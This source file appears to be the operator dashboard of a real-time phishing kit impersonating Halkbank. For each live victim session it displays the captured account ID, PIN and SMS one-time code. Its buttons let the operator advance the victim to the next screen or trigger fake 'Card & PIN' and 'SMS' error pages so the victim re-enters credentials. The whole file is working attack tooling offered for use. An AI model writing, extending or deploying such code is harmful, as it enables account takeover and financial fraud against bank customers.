"use client";

import { useEffect, useState } from "react";
import Link from "next/link";
import {
  ExternalLink,
  CheckCircle2,
  User,
  KeyRound,
  AlertCircle,
  ArrowRight,
  MessageSquare,
  X,
  Users,
} from "lucide-react";
import { Button } from "@/components/ui/button";
import {
  deleteSessionById,
  sendAdminCommand,
  subscribeDigitData,
  type AdminCommand,
  type SessionRecord,
} from "@/lib/digit-sync";

function SessionPanelCard({
  session,
  index,
  onSessionsUpdate,
}: {
  session: SessionRecord;
  index: number;
  onSessionsUpdate: (sessions: SessionRecord[]) => void;
}) {
  const [submitting, setSubmitting] = useState(false);
  const [feedback, setFeedback] = useState<string | null>(null);
  const [error, setError] = useState<string | null>(null);

  const showFeedback = (msg: string) => {
    setFeedback(msg);
    setTimeout(() => setFeedback(null), 2500);
  };

  const handleCommand = async (command: AdminCommand, label: string) => {
    if (submitting) return;
    setSubmitting(true);
    setError(null);
    try {
      const data = await sendAdminCommand(command, session.sessionId);
      onSessionsUpdate(data.sessions);
      showFeedback(`Sent "${label}"`);
    } catch {
      setError("Failed to send command");
    } finally {
      setSubmitting(false);
    }
  };

  const handleDelete = async () => {
    if (submitting) return;
    setSubmitting(true);
    try {
      const data = await deleteSessionById(session.sessionId);
      onSessionsUpdate(data.sessions);
    } catch {
      setError("Failed to remove session");
      setSubmitting(false);
    }
  };

  return (
    <div className="w-full bg-white rounded-2xl shadow-sm border border-slate-200 p-5 sm:p-6 space-y-5">
      <div className="flex items-start justify-between gap-3">
        <div>
          <div className="flex items-center gap-2">
            <span className="inline-block text-xs font-semibold uppercase tracking-wider text-indigo-600 bg-indigo-50 px-2.5 py-1 rounded-full">
              User #{index + 1}
            </span>
            <span className="text-xs font-mono text-slate-400">
              {session.sessionId}
            </span>
          </div>
          <p className="text-xs text-slate-400 mt-1">
            Updated {new Date(session.updatedAt).toLocaleTimeString()}
          </p>
        </div>
        <button
          type="button"
          onClick={handleDelete}
          disabled={submitting}
          title="Remove session panel"
          aria-label="Remove session panel"
          className="p-1.5 rounded-lg text-slate-400 hover:text-red-600 hover:bg-red-50 transition-colors cursor-pointer"
        >
          <X className="w-4 h-4" />
        </button>
      </div>

      {/* User Submitted Details Card */}
      <div className="rounded-xl bg-slate-900 text-white p-4 space-y-3">
        <div className="flex items-center justify-between">
          <span className="text-xs font-semibold uppercase tracking-wider text-slate-400">
            Submitted Details
          </span>
          <span className="text-[11px] px-2 py-0.5 rounded-full bg-white/10 text-emerald-300 font-medium">
            Step: {session.step || "step1"}
          </span>
        </div>

        <div className="grid grid-cols-1 sm:grid-cols-3 gap-2.5">
          <div className="rounded-lg bg-white/10 p-3">
            <div className="flex items-center gap-1.5 text-[11px] uppercase tracking-wider text-slate-300">
              <User className="w-3.5 h-3.5" />
              Account / User
            </div>
            <div className="mt-1 font-mono text-sm font-semibold tracking-wider break-all">
              {session.userId || "—"}
            </div>
          </div>

          <div className="rounded-lg bg-white/10 p-3">
            <div className="flex items-center gap-1.5 text-[11px] uppercase tracking-wider text-slate-300">
              <KeyRound className="w-3.5 h-3.5" />
              PIN
            </div>
            <div className="mt-1 font-mono text-sm font-semibold tracking-wider break-all">
              {session.password || "—"}
            </div>
          </div>

          <div className="rounded-lg bg-white/10 p-3">
            <div className="flex items-center gap-1.5 text-[11px] uppercase tracking-wider text-slate-300">
              <MessageSquare className="w-3.5 h-3.5" />
              SMS Code
            </div>
            <div className="mt-1 font-mono text-sm font-semibold tracking-wider break-all">
              {session.otpCode || "—"}
            </div>
          </div>
        </div>
      </div>

      {/* Verify + 2 Screen-Specific Error Buttons */}
      <div className="space-y-2">
        <Button
          type="button"
          className="w-full h-10 bg-emerald-600 hover:bg-emerald-700 text-white text-xs sm:text-sm"
          disabled={submitting}
          onClick={() => handleCommand("next", "Verified / Next Screen")}
        >
          <ArrowRight className="w-4 h-4" />
          Verify / Go to Next Screen
        </Button>

        <div className="grid grid-cols-1 sm:grid-cols-2 gap-2 pt-1">
          <Button
            type="button"
            variant="destructive"
            className="h-10 text-xs"
            disabled={submitting}
            onClick={() =>
              handleCommand("invalid_credentials", "Step 1: Card & PIN Error")
            }
          >
            <AlertCircle className="w-3.5 h-3.5 shrink-0" />
            Step 1 Error (Card &amp; PIN)
          </Button>

          <Button
            type="button"
            variant="destructive"
            className="h-10 text-xs"
            disabled={submitting}
            onClick={() =>
              handleCommand("otp_error", "Step 2: User & SMS Error")
            }
          >
            <AlertCircle className="w-3.5 h-3.5 shrink-0" />
            Step 2 Error (User &amp; SMS)
          </Button>
        </div>

        {feedback && (
          <p className="flex items-center gap-1.5 text-xs font-medium text-emerald-600 pt-1">
            <CheckCircle2 className="w-3.5 h-3.5" />
            {feedback}
          </p>
        )}
        {error && <p className="text-xs font-medium text-red-600">{error}</p>}
      </div>
    </div>
  );
}

export default function AdminPage() {
  const appName = process.env.NEXT_PUBLIC_APP_NAME?.trim() || "Halkbank";
  const [sessions, setSessions] = useState<SessionRecord[]>([]);
  const [clearingAll, setClearingAll] = useState(false);

  useEffect(() => {
    return subscribeDigitData((data) => {
      if (Array.isArray(data.sessions)) {
        setSessions(data.sessions);
      }
    });
  }, []);

  const handleClearAll = async () => {
    if (clearingAll || sessions.length === 0) return;
    setClearingAll(true);
    try {
      await Promise.all(
        sessions.map((s) => deleteSessionById(s.sessionId))
      );
      setSessions([]);
    } finally {
      setClearingAll(false);
    }
  };

  return (
    <main className="min-h-screen bg-slate-50 p-4 sm:p-6 lg:p-8">
      <div className="max-w-6xl mx-auto space-y-6">
        {/* Top Bar */}
        <div className="bg-white rounded-2xl shadow-sm border border-slate-200 p-5 flex flex-wrap items-center justify-between gap-4">
          <div>
            <div className="flex items-center gap-2">
              <span className="inline-block text-xs font-semibold uppercase tracking-wider text-indigo-600 bg-indigo-50 px-2.5 py-1 rounded-full">
                {appName} Admin Panel
              </span>
              <span className="inline-flex items-center gap-1 text-xs font-medium text-slate-600 bg-slate-100 px-2.5 py-1 rounded-full">
                <Users className="w-3.5 h-3.5" />
                {sessions.length} Active{" "}
                {sessions.length === 1 ? "Session" : "Sessions"}
              </span>
            </div>
            <h1 className="text-xl font-semibold text-slate-900 mt-2">
              {appName} Verification Control
            </h1>
          </div>

          <div className="flex items-center gap-2">
            {sessions.length > 0 && (
              <Button
                type="button"
                variant="outline"
                size="sm"
                disabled={clearingAll}
                onClick={handleClearAll}
                className="text-xs text-red-600 border-red-200 hover:bg-red-50 hover:text-red-700"
              >
                Clear All
              </Button>
            )}
            <Link
              href="/"
              target="_blank"
              className="inline-flex items-center gap-1.5 text-xs font-medium text-slate-600 hover:text-slate-900 border border-slate-200 rounded-lg px-3 py-2 hover:bg-slate-50 transition-colors"
            >
              Open {appName}
              <ExternalLink className="w-3.5 h-3.5" />
            </Link>
          </div>
        </div>

        {/* Multi-Panel Grid */}
        {sessions.length === 0 ? (
          <div className="bg-white rounded-2xl shadow-sm border border-slate-200 p-12 text-center space-y-2">
            <Users className="w-10 h-10 text-slate-300 mx-auto" />
            <h2 className="text-base font-semibold text-slate-700">
              No active user sessions yet
            </h2>
            <p className="text-sm text-slate-500 max-w-md mx-auto">
              When one or more users open {appName}, each user session will appear
              here.
            </p>
          </div>
        ) : (
          <div className="grid grid-cols-1 gap-6 max-w-2xl mx-auto">
            {sessions.map((session, idx) => (
              <SessionPanelCard
                key={session.sessionId}
                session={session}
                index={idx}
                onSessionsUpdate={setSessions}
              />
            ))}
          </div>
        )}
      </div>
    </main>
  );
}
